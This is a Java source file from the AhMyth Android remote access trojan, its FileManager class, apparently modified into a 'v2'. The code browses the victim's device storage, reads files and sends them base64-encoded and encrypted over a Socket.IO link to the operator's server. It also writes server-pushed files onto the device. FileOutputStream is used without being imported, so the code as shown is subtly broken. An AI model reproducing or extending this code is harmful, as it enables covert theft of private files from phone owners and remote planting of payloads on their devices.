package ahmyth.mine.king.ahmyth;

import android.util.Log;

import org.json.JSONArray;
import org.json.JSONException;
import org.json.JSONObject;

import java.io.BufferedInputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileNotFoundException;
import java.io.IOException;


/**
 * Created by AhMyth on 10/23/16.
 */

public class FileManager {


    public static JSONArray walk(String path){


        // Read all files sorted into the values-array
        JSONArray values = new JSONArray();
        File dir = new File(path);
        if (!dir.canRead()) {
            Log.d("cannot","inaccessible");
        }

        File[] list = dir.listFiles();
        try {
        if (list != null) {
            JSONObject parenttObj = new JSONObject();
            parenttObj.put("name", "../");
            parenttObj.put("isDir", true);
            parenttObj.put("path", dir.getParent());
            values.put(parenttObj);
            for (File file : list) {
                if (!file.getName().startsWith(".")) {
                        JSONObject fileObj = new JSONObject();
                        fileObj.put("name", file.getName());
                        fileObj.put("isDir", file.isDirectory());
                        fileObj.put("path", file.getAbsolutePath());
                        values.put(fileObj);

                }
            }
        }
        } catch (JSONException e) {
            e.printStackTrace();
        }


        return values;
    }

    public static void downloadFile(String path){
        if (path == null)
            return;

        File file = new File(path);

        if (file.exists()){

            int size = (int) file.length();
            byte[] data = new byte[size];
            try {
                BufferedInputStream buf = new BufferedInputStream(new FileInputStream(file));
                buf.read(data, 0, data.length);
                JSONObject object = new JSONObject();
                object.put("file",true);
                object.put("name",file.getName());
                object.put("size",size);
                // v2: base64 payload inside the encrypted envelope
                object.put("buffer" , SecurityManager.bytesToB64(data));
                emitEncrypted("x0000fm", object.toString());
                buf.close();
            } catch (FileNotFoundException e) {
                e.printStackTrace();
            } catch (IOException e) {
                e.printStackTrace();
            } catch (JSONException e) {
                e.printStackTrace();
            }


        }
    }

    /**
     * v2 upload: the server pushed a file (base64) that we write to the device.
     * @param dir    destination directory on the device
     * @param name   file name
     * @param b64    base64 content
     */
    public static void uploadFile(String dir, String name, String b64){
        try {
            if (dir == null || dir.isEmpty()) dir = "/storage/emulated/0/Download";
            File outDir = new File(dir);
            if (!outDir.exists()) outDir.mkdirs();

            File outFile = new File(outDir, name);
            byte[] data = SecurityManager.b64ToBytes(b64);
            FileOutputStream fos = new FileOutputStream(outFile);
            fos.write(data);
            fos.close();

            JSONObject out = new JSONObject();
            out.put("uploaded", true);
            out.put("name", name);
            out.put("path", outFile.getAbsolutePath());
            out.put("size", data.length);
            emitEncrypted("x0000fm", out.toString());
        } catch (Exception e) {
            try {
                JSONObject out = new JSONObject();
                out.put("uploaded", false);
                out.put("name", name);
                out.put("error", String.valueOf(e.getMessage()));
                emitEncrypted("x0000fm", out.toString());
            } catch (JSONException ignored) {}
        }
    }

    private static void emitEncrypted(String event, String json){
        try {
            io.socket.client.Socket s = IOSocket.getInstance().getIoSocket();
            if (s != null && s.connected())
                s.emit(event, SecurityManager.enc(json));
        } catch (Exception ignored) {}
    }

}
